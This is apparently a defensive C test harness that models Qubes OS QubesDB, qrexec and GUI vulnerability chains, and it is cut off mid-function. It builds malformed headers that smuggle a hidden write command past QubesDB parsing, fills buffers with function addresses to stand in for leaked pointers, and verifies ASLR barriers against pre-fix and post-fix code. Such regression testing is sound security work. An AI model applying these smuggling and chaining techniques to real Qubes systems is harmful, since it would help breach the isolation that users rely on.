/*
 * Qubes OS 4.3.2 Multi-Step Userspace Chain Verification Suite
 * Lane 23: lane-23-chain-qrexec-qubesdb-gui-userspace
 *
 * Models and verifies three 2-step Info-Leak (ASLR Bypass) + Stage-2 Memory
 * Corruption chains end-to-end in C using common/pc_guard.h:
 *
 *   1. Chain C5-A (2-Step dom0 Userspace Chain):
 *      - Stage 1: #11322 QubesDB dom0 26-29 byte uninitialized stack/padding
 *        disclosure in 72-byte struct qdb_hdr.
 *      - Barrier 1: Linux x86-64 fork() + execve() per-process ASLR isolation
 *        showing a one-shot qubesdb-write child has randomized PIE/stack/libc/
 *        heap addresses distinct from long-running dom0 daemons and vanishes
 *        from /proc/<pid>/maps immediately on exit.
 *      - Barrier 2: Oracle-assisted Stage-2 tests handing exact live
 *        &pc_canary_observer and PT_GNU_RELRO .got addresses to every guest-
 *        reachable Stage-2 handler across qubesdb-daemon (Pass-2 CMD_RM,
 *        QDB_RESP_OK, CMD_WATCH/UNWATCH, OOM write + s6 wire/buffer/argv),
 *        qrexec-daemon (#11331a policy_pending[256] .bss OOB read & NULL cmd),
 *        qubes-guid (clipboard QSB-127, border #11316/P4-01, _NET_WORKAREA
 *        P4-02, plus local-only -p #11330a vchan unreachability gate & Full
 *        RELRO .got PROT_READ #PF), and pacat-simple-vchan (#11330c PCM ring
 *        buffer, NULL play_stream cork, and reconnect double io_free).
 *
 *   2. Chain C5-B (2-Step opt-in sys-gui -> AppVM qubes-gui-agent-linux #11330b):
 *      - Stage 1 MSG_CLIPBOARD_DATA uint32_t len+1 wraparound & glibc >= 2.34
 *        Safe-Linking tcache barrier + Stage 2 handle_window_flags Atom
 *        new_state_list[12] stack OOB inside a two-frame outer -> inner call
 *        hierarchy attempting a saved-RBP leave;ret pivot under Fedora SSP
 *        (-fstack-protector-strong -fno-omit-frame-pointer -D_FORTIFY_SOURCE=3).
 *
 *   3. Chain C5-C (2-Step Client Qube -> Classic Split-GPG Vault 07-LOW):
 *      - Stage 1 parse_options --trusted-key / --trust-model trustdb.gpg
 *        option bypass chained into Stage 2 < 2.0.88 process_in 2-chunk (1+7)
 *        and 8-chunk (1*7+50) split 8-byte header stack OOB over a real Linux
 *        pipe() under Fedora SSP/FORTIFY, versus post-fix 2.0.88 + s6.
 *
 * Non-weaponized defensive QA harness: zero shellcode, zero ROP payloads,
 * zero offensive code.
 */

#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#if defined(__has_include)
#  if __has_include("pc_guard.h")
#    include "pc_guard.h"
#  elif __has_include("../../common/pc_guard.h")
#    include "../../common/pc_guard.h"
#  else
#    error "Cannot locate pc_guard.h"
#  endif
#else
#  include "pc_guard.h"
#endif

#include <assert.h>
#include <ctype.h>
#include <dlfcn.h>
#include <elf.h>
#include <errno.h>
#include <fcntl.h>
#include <getopt.h>
#include <limits.h>
#include <link.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#if defined(__SANITIZE_ADDRESS__)
#define LANE23_ASAN_ACTIVE 1
#elif defined(__has_feature)
#if __has_feature(address_sanitizer)
#define LANE23_ASAN_ACTIVE 1
#endif
#endif
#ifndef LANE23_ASAN_ACTIVE
#define LANE23_ASAN_ACTIVE 0
#endif

extern char **environ;

static char g_self_exe[4096];
static volatile uint64_t g_sink_u64 = 0;
__attribute__((unused)) static char g_log_sink[256];

__attribute__((noinline, used))
static size_t opaque_size(size_t n) {
    volatile size_t v = n;
    return v;
}

__attribute__((noinline, unused))
static uintptr_t opaque_uptr(uintptr_t v_in) {
    volatile uintptr_t v = v_in;
    return v;
}

static void write_all_or_ignore(int fd, const void *buf, size_t len) {
    const unsigned char *p = (const unsigned char *)buf;
    size_t done = 0;
    while (done < len) {
        ssize_t w = write(fd, p + done, len - done);
        if (w <= 0) {
            break;
        }
        done += (size_t)w;
    }
}

static size_t read_all_bytes(int fd, void *buf, size_t len) {
    unsigned char *p = (unsigned char *)buf;
    size_t done = 0;
    while (done < len) {
        ssize_t r = read(fd, p + done, len - done);
        if (r <= 0) {
            break;
        }
        done += (size_t)r;
    }
    return done;
}

/* =========================================================================
 * 0. Positive pc_guard Calibration Control
 * ========================================================================= */
static void subtest_00_positive_calibration(void *ctx) {
    (void)ctx;
    struct {
        void (*fn)(void);
    } target;
    pc_poison_with_canary_fn(&target, sizeof(target));
    target.fn();
}

/* =========================================================================
 * Shared Live-Daemon ASLR & PT_GNU_RELRO .got Oracle Helper (Chain C5-A)
 * ========================================================================= */
typedef struct {
    uintptr_t relro_lo;
    uintptr_t relro_hi;
    uintptr_t got_slot;
    int found_relro;
    int bind_now;
} relro_info_t;

static int find_main_relro_cb(struct dl_phdr_info *info, size_t size, void *data) {
    (void)size;
    relro_info_t *out = (relro_info_t *)data;
    if (!info->dlpi_name || info->dlpi_name[0] != '\0') {
        return 0;
    }
    const ElfW(Dyn) *dyn = NULL;
    for (int i = 0; i < info->dlpi_phnum; i++) {
        const ElfW(Phdr) *ph = &info->dlpi_phdr[i];
        if (ph->p_type == PT_GNU_RELRO) {
            out->relro_lo = (uintptr_t)(info->dlpi_addr + ph->p_vaddr);
            out->relro_hi = (uintptr_t)(out->relro_lo + ph->p_memsz);
            out->found_relro = 1;
        } else if (ph->p_type == PT_DYNAMIC) {
            dyn = (const ElfW(Dyn) *)(uintptr_t)(info->dlpi_addr + ph->p_vaddr);
        }
    }
    if (dyn && out->found_relro) {
        const ElfW(Rela) *jmprel = NULL;
        size_t pltrelsz = 0;
        const ElfW(Rela) *rela = NULL;
        size_t relasz = 0;
        for (const ElfW(Dyn) *d = dyn; d->d_tag != DT_NULL; d++) {
            if (d->d_tag == DT_BIND_NOW) {
                out->bind_now = 1;
            } else if (d->d_tag == DT_FLAGS && (d->d_un.d_val & DF_BIND_NOW)) {
                out->bind_now = 1;
            } else if (d->d_tag == DT_FLAGS_1 && (d->d_un.d_val & DF_1_NOW)) {
                out->bind_now = 1;
            } else if (d->d_tag == DT_JMPREL) {
                jmprel = (const ElfW(Rela) *)(uintptr_t)d->d_un.d_ptr;
            } else if (d->d_tag == DT_PLTRELSZ) {
                pltrelsz = (size_t)d->d_un.d_val;
            } else if (d->d_tag == DT_RELA) {
                rela = (const ElfW(Rela) *)(uintptr_t)d->d_un.d_ptr;
            } else if (d->d_tag == DT_RELASZ) {
                relasz = (size_t)d->d_un.d_val;
            }
        }
        if (jmprel && (uintptr_t)jmprel < info->dlpi_addr) {
            jmprel = (const ElfW(Rela) *)((uintptr_t)jmprel + info->dlpi_addr);
        }
        if (rela && (uintptr_t)rela < info->dlpi_addr) {
            rela = (const ElfW(Rela) *)((uintptr_t)rela + info->dlpi_addr);
        }
        for (size_t i = 0; jmprel && (i + 1) * sizeof(ElfW(Rela)) <= pltrelsz; i++) {
            uintptr_t slot = (uintptr_t)(info->dlpi_addr + jmprel[i].r_offset);
            if (slot >= out->relro_lo && slot + sizeof(uintptr_t) <= out->relro_hi &&
                *(const uintptr_t *)slot != 0) {
                out->got_slot = slot;
                break;
            }
        }
        if (!out->got_slot) {
            for (size_t i = 0; rela && (i + 1) * sizeof(ElfW(Rela)) <= relasz; i++) {
                uint32_t rtype = (uint32_t)ELF64_R_TYPE(rela[i].r_info);
                if (rtype == R_X86_64_GLOB_DAT || rtype == R_X86_64_JUMP_SLOT) {
                    uintptr_t slot = (uintptr_t)(info->dlpi_addr + rela[i].r_offset);
                    if (slot >= out->relro_lo && slot + sizeof(uintptr_t) <= out->relro_hi &&
                        *(const uintptr_t *)slot != 0) {
                        out->got_slot = slot;
                        break;
                    }
                }
            }
        }
    }
    return 1;
}

typedef struct {
    uintptr_t canary_observer_fn;
    uintptr_t daemon_pie_text;
    uintptr_t daemon_stack_rbp;
    uintptr_t daemon_libc_fn;
    relro_info_t relro;
} aslr_oracle_t;

__attribute__((noinline, used))
static void capture_live_daemon_oracle(aslr_oracle_t *o) {
    memset(o, 0, sizeof(*o));
    o->canary_observer_fn = (uintptr_t)&pc_canary_observer;
    o->daemon_pie_text = (uintptr_t)&capture_live_daemon_oracle;
    o->daemon_stack_rbp = (uintptr_t)__builtin_frame_address(0);
    o->daemon_libc_fn = (uintptr_t)&read;
    dl_iterate_phdr(find_main_relro_cb, &o->relro);
}

static void poison_buf_with_oracle(void *buf, size_t len, const aslr_oracle_t *o) {
    uintptr_t fn = o->canary_observer_fn;
    unsigned char *p = (unsigned char *)buf;
    size_t i = 0;
    for (; i + sizeof(uintptr_t) <= len; i += sizeof(uintptr_t)) {
        memcpy(p + i, &fn, sizeof(uintptr_t));
    }
    for (; i < len; i++) {
        p[i] = 0x5a;
    }
}

/* =========================================================================
 * 1. CHAIN C5-A: Stage 1 (#11322 QubesDB 72B qdb_hdr Stack/Padding Leak) +
 *    Barrier 1 (execve() Per-Process ASLR Isolation & Process Exit) +
 *    Barrier 2 (Oracle-Assisted Stage-2 Tests Across 4 dom0 Daemons)
 * ========================================================================= */
#define QDB_MAX_DATA      3072U
#define QDB_MAX_PATH      64U
#define QDB_CMD_WRITE     1U
#define QDB_CMD_RM        4U
#define QDB_CMD_WATCH     5U
#define QDB_CMD_UNWATCH   6U
#define QDB_RESP_OK       7U
#define QDB_RESP_ERROR    9U
#define QDB_RESP_READ     10U
#define QDB_RESP_WATCH    13U

struct qdb_hdr {
    uint8_t type;
    char path[QDB_MAX_PATH];
    /* 3 bytes of unnamed compiler alignment padding at wire offsets 65..67 */
    uint32_t data_len;
};

_Static_assert(sizeof(struct qdb_hdr) == 72, "qdb_hdr must be 72 bytes on x86_64");
_Static_assert(offsetof(struct qdb_hdr, data_len) == 68, "qdb_hdr has 3 padding bytes at 65..67");

typedef struct {
    int pid;
    uintptr_t pie_text_addr;
    uintptr_t stack_rbp_addr;
    uintptr_t heap_addr;
    uintptr_t libc_fn_addr;
    size_t leaked_45;
    size_t daemon_scrub_leaked_45;
    unsigned char wire_hdr[sizeof(struct qdb_hdr)];
} aslr_snapshot_t;

__attribute__((noinline, used))
static int qdb_verify_hdr_c5a(struct qdb_hdr *untrusted_hdr) {
    if (untrusted_hdr->type != QDB_CMD_WRITE && untrusted_hdr->type != QDB_CMD_RM) {
        return 0;
    }
    untrusted_hdr->path[sizeof(untrusted_hdr->path) - 1] = '\0';
    size_t len = strlen(untrusted_hdr->path);
    if (len == 0 && untrusted_hdr->type == QDB_CMD_WRITE) {
        return 0;
    }
    for (size_t i = 0; i < len; i++) {
        unsigned char c = (unsigned char)untrusted_hdr->path[i];
        if (!(isalnum(c) || c == '/' || c == '-' || c == '_' || c == '.')) {
            return 0;
        }
    }
    if (untrusted_hdr->data_len >= QDB_MAX_DATA) {
        return 0;
    }
#ifdef FIX_APPLIED
    {
        /* Upstream qubes-core-qubesdb PR #86 / v4.3.4 daemon clean_hdr scrub */
        struct qdb_hdr clean_hdr;
        memset(&clean_hdr, 0, sizeof(clean_hdr));
        clean_hdr.type = untrusted_hdr->type;
        memcpy(clean_hdr.path, untrusted_hdr->path, len);
        clean_hdr.data_len = untrusted_hdr->data_len;
        memcpy(untrusted_hdr, &clean_hdr, sizeof(*untrusted_hdr));
    }
#endif
    return 1;
}

__attribute__((noinline, used))
static void qdb_seed_client_stack_residue(uintptr_t pie_addr,
                                          uintptr_t stk_addr,
                                          uintptr_t libc_addr,
                                          uintptr_t heap_addr) {
    volatile uintptr_t frame_words[24];
    for (size_t i = 0; i < 24; i += 4) {
        frame_words[i + 0] = pie_addr ^ (i * 0x101ULL);
        frame_words[i + 1] = stk_addr + i * 8ULL;
        frame_words[i + 2] = libc_addr;
        frame_words[i + 3] = heap_addr;
    }
    asm volatile("" : : "r"((const void *)frame_words) : "memory");
}

__attribute__((noinline, used))
static int qdb_oneshot_client_write_c5a(const char *path,
                                        uint32_t val_len,
                                        unsigned char out_wire[sizeof(struct qdb_hdr)]) {
    struct qdb_hdr hdr;
#ifdef FIX_APPLIED
    /* Upstream qubes-core-qubesdb PR #86 / v4.3.4 client struct qdb_hdr = { 0 } */
    memset(&hdr, 0, sizeof(hdr));
#endif
    hdr.type = QDB_CMD_WRITE;
    strcpy(hdr.path, path);
    hdr.data_len = val_len;
    if (!qdb_verify_hdr_c5a(&hdr)) {
        return 0;
    }
    memcpy(out_wire, &hdr, sizeof(hdr));
    return 1;
}

/*
 * For path = "/live-audit/test-key" (strlen == 20):
 *   wire[0]      = type (1B)
 *   wire[1..20]  = path chars (20B)
 *   wire[21]     = NUL terminator (1B)
 *   wire[22..63] = 42 post-NUL bytes surviving verify_hdr path[63]='\0'
 *   wire[64]     = path[63] zeroed by verify_hdr (1B)
 *   wire[65..67] = 3-byte unnamed struct alignment padding
 *   wire[68..71] = data_len (4B)
 * Total surviving tail + alignment padding window = 42 + 3 = 45 bytes
 * (matching live Trace 26 & Trace 44 "26/45 -> 0/45").
 */
static size_t count_qdb_surviving_tail_bytes(const unsigned char *wire, size_t path_len) {
    size_t leaked = 0;
    for (size_t off = 1 + path_len + 1; off < QDB_MAX_PATH; off++) {
        if (wire[off] != 0) {
            leaked++;
        }
    }
    for (size_t off = 65; off < 68; off++) {
        if (wire[off] != 0) {
            leaked++;
        }
    }
    return leaked;
}

static int run_oneshot_aslr_helper(int wfd) {
    aslr_snapshot_t snap;
    memset(&snap, 0, sizeof(snap));
    snap.pid = (int)getpid();
    snap.pie_text_addr = (uintptr_t)&run_oneshot_aslr_helper;
    snap.stack_rbp_addr = (uintptr_t)__builtin_frame_address(0);
    void *hp = malloc(64);
    if (!hp) {
        return 2;
    }
    memset(hp, 0x77, 64);
    snap.heap_addr = (uintptr_t)sbrk(0);
    snap.libc_fn_addr = (uintptr_t)&read;

    const char *audit_path = "/live-audit/test-key"; /* strlen == 20 -> 45B window */
    qdb_seed_client_stack_residue(
        snap.pie_text_addr | 0x0101010101010000ULL,
        snap.stack_rbp_addr | 0x0101000000000000ULL,
        snap.libc_fn_addr | 0x0101000000000000ULL,
        snap.heap_addr | 0x0101000000000000ULL);
    if (!qdb_oneshot_client_write_c5a(audit_path, 11, snap.wire_hdr)) {
        free(hp);
        return 3;
    }
    snap.leaked_45 = count_qdb_surviving_tail_bytes(snap.wire_hdr, strlen(audit_path));

    /* Also test unzeroed 4.3.3 client header scrubbed by daemon verify_hdr() */
    struct qdb_hdr unzeroed_client;
    memset(&unzeroed_client, 0x5c, sizeof(unzeroed_client));
    unzeroed_client.type = QDB_CMD_WRITE;
    strcpy(unzeroed_client.path, audit_path);
    unzeroed_client.data_len = 16;
    if (!qdb_verify_hdr_c5a(&unzeroed_client)) {
        free(hp);
        return 4;
    }
    snap.daemon_scrub_leaked_45 = count_qdb_surviving_tail_bytes(
        (const unsigned char *)&unzeroed_client, strlen(audit_path));

    free(hp);
    write_all_or_ignore(wfd, &snap, sizeof(snap));
    close(wfd);
    return 0;
}

static int spawn_oneshot_qubesdb_write_execve(aslr_snapshot_t *out_snap) {
    int pfd[2];
    if (pipe(pfd) != 0) {
        return -1;
    }
    pid_t pid = fork();
    if (pid < 0) {
        close(pfd[0]);
        close(pfd[1]);
        return -1;
    }
    if (pid == 0) {
        close(pfd[0]);
        int fl = fcntl(pfd[1], F_GETFD);
        if (fl >= 0) {
            (void)fcntl(pfd[1], F_SETFD, fl & ~FD_CLOEXEC);
        }
        char fd_arg[32];
        snprintf(fd_arg, sizeof(fd_arg), "%d", pfd[1]);
        char *args[] = {g_self_exe, (char *)"--aslr-oneshot-helper", fd_arg, NULL};
        execve(g_self_exe, args, environ);
        _exit(127);
    }
    close(pfd[1]);
    memset(out_snap, 0, sizeof(*out_snap));
    size_t got = read_all_bytes(pfd[0], out_snap, sizeof(*out_snap));
    close(pfd[0]);
    int wst = 0;
    if (waitpid(pid, &wst, 0) != pid) {
        return -1;
    }
    if (!WIFEXITED(wst) || WEXITSTATUS(wst) != 0 || got != sizeof(*out_snap)) {
        return -1;
    }
    return 0;
}

static void subtest_c5a_barrier1_aslr(void *ctx) {
    (void)ctx;
    int rfd = open("/proc/sys/kernel/randomize_va_space", O_RDONLY);
    if (rfd >= 0) {
        char rbuf[16];
        memset(rbuf, 0, sizeof(rbuf));
        ssize_t rn = read(rfd, rbuf, sizeof(rbuf) - 1);
        close(rfd);
        if (rn <= 0 || atoi(rbuf) < 2) {
            exit(30);
        }
    }

    uintptr_t daemon_pie = (uintptr_t)&run_oneshot_aslr_helper;
    uintptr_t daemon_stack_rbp = (uintptr_t)__builtin_frame_address(0);
    void *daemon_hp = malloc(64);
    if (!daemon_hp) {
        exit(31);
    }
    uintptr_t daemon_heap = (uintptr_t)sbrk(0);
    uintptr_t daemon_libc = (uintptr_t)&read;

    aslr_snapshot_t s1, s2;
    if (spawn_oneshot_qubesdb_write_execve(&s1) != 0 ||
        spawn_oneshot_qubesdb_write_execve(&s2) != 0) {
        free(daemon_hp);
        exit(32);
    }
    free(daemon_hp);

    /* Barrier 1A: Per-execve() ASLR isolation between one-shot client & daemon */
    if (s1.pie_text_addr == daemon_pie || s2.pie_text_addr == daemon_pie ||
        s1.pie_text_addr == s2.pie_text_addr) {
        exit(33);
    }
    if (s1.stack_rbp_addr == daemon_stack_rbp || s2.stack_rbp_addr == daemon_stack_rbp) {
        exit(34);
    }
    if (s1.libc_fn_addr == daemon_libc || s2.libc_fn_addr == daemon_libc) {
        exit(35);
    }
    if (s1.heap_addr == daemon_heap || s2.heap_addr == daemon_heap) {
        exit(36);
    }

    /* Barrier 1B: One-shot qubesdb-write address space vanished upon exit */
    char maps_path1[64], maps_path2[64];
    snprintf(maps_path1, sizeof(maps_path1), "/proc/%d/maps", s1.pid);
    snprintf(maps_path2, sizeof(maps_path2), "/proc/%d/maps", s2.pid);
    if (access(maps_path1, F_OK) == 0 || access(maps_path2, F_OK) == 0) {
        exit(37);
    }

    printf("  [ASLR-BARRIER1] daemon(pie=0x%llx stack=0x%llx brk=0x%llx libc=0x%llx) "
           "!= oneshot1(pid=%d pie=0x%llx stack=0x%llx brk=0x%llx libc=0x%llx maps=ENOENT) "
           "!= oneshot2(pid=%d pie=0x%llx stack=0x%llx maps=ENOENT) "
           "stage1_11322_leaked=%zu/45 daemon_scrub_leaked=%zu/45\n",
           (unsigned long long)daemon_pie,
           (unsigned long long)daemon_stack_rbp,
           (unsigned long long)daemon_heap,
           (unsigned long long)daemon_libc,
           s1.pid,
           (unsigned long long)s1.pie_text_addr,
           (unsigned long long)s1.stack_rbp_addr,
           (unsigned long long)s1.heap_addr,
           (unsigned long long)s1.libc_fn_addr,
           s2.pid,
           (unsigned long long)s2.pie_text_addr,
           (unsigned long long)s2.stack_rbp_addr,
           s1.leaked_45,
           s1.daemon_scrub_leaked_45);
    fflush(stdout);

#ifdef FIX_APPLIED
    if (s1.leaked_45 != 0 || s2.leaked_45 != 0 ||
        s1.daemon_scrub_leaked_45 != 0 || s2.daemon_scrub_leaked_45 != 0) {
        exit(38);
    }
#else
    if (s1.daemon_scrub_leaked_45 == 0) {
        exit(39);
    }
#if !LANE23_ASAN_ACTIVE
    if (s1.leaked_45 == 0) {
        exit(40);
    }
#endif
    exit(1);
#endif
}

/* =========================================================================
 * 2. CHAIN C5-A Barrier 2A: Oracle-Assisted qubesdb-daemon Pass-2 + s6
 * ========================================================================= */
#define QDB_BUFFER_SIZE_MIN 4096

struct qdb_kv_entry {
    char path[QDB_MAX_PATH];
    char *value;
    int value_len;
    bool in_use;
};

typedef int (*qdb_watch_notify_cb_t)(void *client_ctx, const struct qdb_hdr *hdr);

struct qdb_daemon_model {
    struct qdb_kv_entry entries[16];
    int watch_count;
    int watch_fired_count;
    qdb_watch_notify_cb_t send_watch_notify;
    unsigned char stream_buf[512];
    size_t stream_len;
    size_t stream_off;
    bool fail_next_alloc;
};

__attribute__((noinline, used))
static int qdb_fixed_write_client_buffered(void *client_ctx, const struct qdb_hdr *hdr) {
    struct qdb_daemon_model *d = (struct qdb_daemon_model *)client_ctx;
    if (hdr && hdr->type == QDB_RESP_WATCH) {
        d->watch_fired_count++;
    }
    return 1;
}

__attribute__((noinline, used))
static void qdb_daemon_model_init(struct qdb_daemon_model *d) {
    memset(d, 0, sizeof(*d));
    d->send_watch_notify = qdb_fixed_write_client_buffered;
}

__attribute__((noinline, used))
static void qdb_daemon_model_fini(struct qdb_daemon_model *d) {
    for (size_t i = 0; i < 16; i++) {
        free(d->entries[i].value);
        d->entries[i].value = NULL;
        d->entries[i].in_use = false;
    }
}

__attribute__((noinline, used))
static int qdb_core_write_c5a(struct qdb_daemon_model *d,
                              const char *path,
                              const char *data,
                              int data_len) {
    struct qdb_kv_entry *slot = NULL;
    for (size_t i = 0; i < 16; i++) {
        if (d->entries[i].in_use && strcmp(d->entries[i].path, path) == 0) {
            slot = &d->entries[i];
            break;
        }
    }
    if (!slot) {
        for (size_t i = 0; i < 16; i++) {
            if (!d->entries[i].in_use) {
                slot = &d->entries[i];
                break;
            }
        }
    }
    if (!slot) {
        return 0;
    }
#ifdef FIX_APPLIED
    char *new_val = d->fail_next_alloc ? NULL : (char *)malloc((size_t)(data_len > 0 ? data_len : 1));
    if (!new_val) {
        return 0;
    }
    if (data_len > 0) {
        memcpy(new_val, data, (size_t)data_len);
    } else {
        new_val[0] = '\0';
    }
    if (!slot->in_use) {
        strncpy(slot->path, path, sizeof(slot->path) - 1);
        slot->path[sizeof(slot->path) - 1] = '\0';
        slot->in_use = true;
    } else {
        free(slot->value);
    }
    slot->value = new_val;
    slot->value_len = data_len;
#else
    if (!slot->in_use) {
        strncpy(slot->path, path, sizeof(slot->path) - 1);
        slot->path[sizeof(slot->path) - 1] = '\0';
        slot->in_use = true;
    } else {
        free(slot->value);
        slot->value = NULL;
        slot->value_len = 0;
    }
    if (d->fail_next_alloc) {
        return 0;
    }
    slot->value = (char *)malloc((size_t)(data_len > 0 ? data_len : 1));
    if (!slot->value) {
        return 0;
    }
    if (data_len > 0) {
        memcpy(slot->value, data, (size_t)data_len);
    } else {
        slot->value[0] = '\0';
    }
    slot->value_len = data_len;
#endif
    if (d->watch_count > 0 && d->send_watch_notify) {
        struct qdb_hdr whdr;
        memset(&whdr, 0, sizeof(whdr));
        whdr.type = QDB_RESP_WATCH;
        strncpy(whdr.path, path, sizeof(whdr.path) - 1);
        d->send_watch_notify(d, &whdr);
    }
    return 1;
}

__attribute__((noinline, used))
static int qdb_core_remove_c5a(struct qdb_daemon_model *d, const char *path) {
    int cmp_len = (int)strlen(path);
#ifdef FIX_APPLIED
    if (cmp_len == 0) {
        return 0;
    }
#endif
    int remove_dir = (path[cmp_len - 1] == '/') ? 1 : 0;
    int removed = 0;
    for (size_t i = 0; i < 16; i++) {
        if (!d->entries[i].in_use) {
            continue;
        }
        bool match = remove_dir
                         ? (strncmp(d->entries[i].path, path, (size_t)cmp_len) == 0)
                         : (strcmp(d->entries[i].path, path) == 0);
        if (match) {
            free(d->entries[i].value);
            d->entries[i].value = NULL;
            d->entries[i].in_use = false;
            removed = 1;
        }
    }
    return removed;
}

__attribute__((noinline, used))
static int qdb_handle_vchan_stream_c5a(struct qdb_daemon_model *d, uint8_t *last_reply_type) {
    while (d->stream_len - d->stream_off >= sizeof(struct qdb_hdr)) {
        struct qdb_hdr hdr;
        memcpy(&hdr, d->stream_buf + d->stream_off, sizeof(hdr));
        d->stream_off += sizeof(hdr);

        if (hdr.type == QDB_RESP_OK) {
#ifdef FIX_APPLIED
            if (hdr.data_len != 0) {
                return 0;
            }
#endif
            *last_reply_type = QDB_RESP_OK;
        } else if (hdr.type == QDB_CMD_RM) {
            if (!qdb_verify_hdr_c5a(&hdr)) {
                *last_reply_type = QDB_RESP_ERROR;
                return 0;
            }
#ifdef FIX_APPLIED
            if (hdr.path[0] == '\0') {
                *last_reply_type = QDB_RESP_ERROR;
                continue;
            }
#endif
            (void)qdb_core_remove_c5a(d, hdr.path);
            *last_reply_type = QDB_RESP_OK;
        } else if (hdr.type == QDB_CMD_WRITE) {
            if (!qdb_verify_hdr_c5a(&hdr) ||
                d->stream_len - d->stream_off < hdr.data_len) {
                *last_reply_type = QDB_RESP_ERROR;
                return 0;
            }
            const char *payload = (const char *)(d->stream_buf + d->stream_off);
            d->stream_off += hdr.data_len;
            int ok = qdb_core_write_c5a(d, hdr.path, payload, (int)hdr.data_len);
            *last_reply_type = ok ? QDB_RESP_OK : QDB_RESP_ERROR;
        } else if (hdr.type == QDB_CMD_WATCH || hdr.type == QDB_CMD_UNWATCH) {
#ifdef FIX_APPLIED
            if (hdr.data_len > 0) {
                if (d->stream_len - d->stream_off >= hdr.data_len) {
                    d->stream_off += hdr.data_len;
                } else {
                    d->stream_off = d->stream_len;
                }
                *last_reply_type = QDB_RESP_ERROR;
                continue;
            }
#endif
            if (hdr.type == QDB_CMD_WATCH) {
                d->watch_count++;
            } else if (d->watch_count > 0) {
                d->watch_count--;
            }
            *last_reply_type = QDB_RESP_OK;
        } else {
            return 0;
        }
    }
    return 1;
}

__attribute__((noinline, used))
static int qdb_s6_buffer_append_guard(int data_count, int size) {
#ifdef FIX_APPLIED
    if (size < 0 || size > INT_MAX - QDB_BUFFER_SIZE_MIN - data_count) {
        return 0;
    }
    return 1;
#else
    long long sum = (long long)size + (long long)data_count;
    if (sum > INT_MAX) {
        return -1;
    }
    return 1;
#endif
}

__attribute__((noinline, used))
static void qdb_s6_cmd_encode_raw_value(char *optarg_val, char *out_buf, size_t out_cap) {
    size_t len = strlen(optarg_val);
#ifdef FIX_APPLIED
    if (len + 1 < out_cap) {
        memcpy(out_buf, optarg_val, len);
        out_buf[len] = '\n';
        out_buf[len + 1] = '\0';
    }
#else
    optarg_val[len] = '\n';
    if (len + 1 < out_cap) {
        memcpy(out_buf, optarg_val, len + 1);
        out_buf[len + 1] = '\0';
    }
#endif
}

static void subtest_c5a_qubesdb_pass2_oracle(void *ctx) {
    (void)ctx;
    aslr_oracle_t oracle;
    capture_live_daemon_oracle(&oracle);

    struct qdb_daemon_model d;
    qdb_daemon_model_init(&d);
    (void)qdb_core_write_c5a(&d, "/keep", "oldval", 6);

    char *heap_empty = strdup("");
    if (!heap_empty) {
        qdb_daemon_model_fini(&d);
        exit(41);
    }
    (void)qdb_core_remove_c5a(&d, heap_empty);
    free(heap_empty);

    struct qdb_hdr rm_hdr;
    poison_buf_with_oracle(&rm_hdr, sizeof(rm_hdr), &oracle);
    rm_hdr.type = QDB_CMD_RM;
    rm_hdr.path[0] = '\0';
    rm_hdr.data_len = 0;
    memcpy(d.stream_buf, &rm_hdr, sizeof(rm_hdr));
    d.stream_len = sizeof(rm_hdr);
    d.stream_off = 0;
    uint8_t rm_reply = 0;
    (void)qdb_handle_vchan_stream_c5a(&d, &rm_reply);

    struct qdb_hdr ok_hdr;
    struct qdb_hdr smuggled_write;
    unsigned char smuggled_val[8];
    poison_buf_with_oracle(&ok_hdr, sizeof(ok_hdr), &oracle);
    poison_buf_with_oracle(&smuggled_write, sizeof(smuggled_write), &oracle);
    poison_buf_with_oracle(smuggled_val, sizeof(smuggled_val), &oracle);

    ok_hdr.type = QDB_RESP_OK;
    ok_hdr.path[0] = '\0';
    ok_hdr.data_len = (uint32_t)(sizeof(smuggled_write) + sizeof(smuggled_val));

    smuggled_write.type = QDB_CMD_WRITE;
    strcpy(smuggled_write.path, "/pass2/q2-smuggled");
    smuggled_write.data_len = (uint32_t)sizeof(smuggled_val);

    d.stream_off = 0;
    d.stream_len = 0;
    memcpy(d.stream_buf + d.stream_len, &ok_hdr, sizeof(ok_hdr));
    d.stream_len += sizeof(ok_hdr);
    memcpy(d.stream_buf + d.stream_len, &smuggled_write, sizeof(smuggled_write));
    d.stream_len += sizeof(smuggled_write);
    memcpy(d.stream_buf + d.stream_len, smuggled_val, sizeof(smuggled_val));
    d.stream_len += sizeof(smuggled_val);

    uint8_t ok_reply = 0;
    int ok_rc = qdb_handle_vchan_stream_c5a(&d, &ok_reply);
    bool smuggled_inserted = false;
    for (size_t i = 0; i < 16; i++) {
        if (d.entries[i].in_use && strcmp(d.entries[i].path, "/pass2/q2-smuggled") == 0) {
            smuggled_inserted = true;
        }
    }

    struct qdb_hdr watch_hdr;
    poison_buf_with_oracle(&watch_hdr, sizeof(watch_hdr), &oracle);
    watch_hdr.type = QDB_CMD_WATCH;
    strcpy(watch_hdr.path, "/keep");
    watch_hdr.data_len = (uint32_t)(sizeof(smuggled_write) + sizeof(smuggled_val));

    strcpy(smuggled_write.path, "/pass2/watch-smuggled");
    d.stream_off = 0;
    d.stream_len = 0;
    memcpy(d.stream_buf + d.stream_len, &watch_hdr, sizeof(watch_hdr));
    d.stream_len += sizeof(watch_hdr);
    memcpy(d.stream_buf + d.stream_len, &smuggled_write, sizeof(smuggled_write));
    d.stream_len += sizeof(smuggled_write);
    memcpy(d.stream_buf + d.stream_len, smuggled_val, sizeof(smuggled_val));
    d.stream_len += sizeof(smuggled_val);
    uint8_t watch_reply = 0;
    (void)qdb_handle_vchan_stream_c5a(&d, &watch_reply);
    bool watch_smuggled = false;
    for (size_t i = 0; i < 16; i++) {
        if (d.entries[i].in_use && strcmp(d.entries[i].path, "/pass2/watch-smuggled") == 0) {
            watch_smuggled = true;
        }
    }

    d.watch_count = 1;
    (void)qdb_core_write_c5a(&d, "/keep", "updated", 7);

    d.fail_next_alloc = true;
    (void)qdb_core_write_c5a(&d, "/keep", "oomval", 6);
    d.fail_next_alloc = false;
    bool keep_preserved = false;
    for (size_t i = 0; i < 16; i++) {
        if (d.entries[i].in_use && strcmp(d.entries[i].path, "/keep") == 0 &&
            d.entries[i].value != NULL && d.entries[i].value_len == 7 &&
            memcmp(d.entries[i].value, "updated", 7) == 0) {
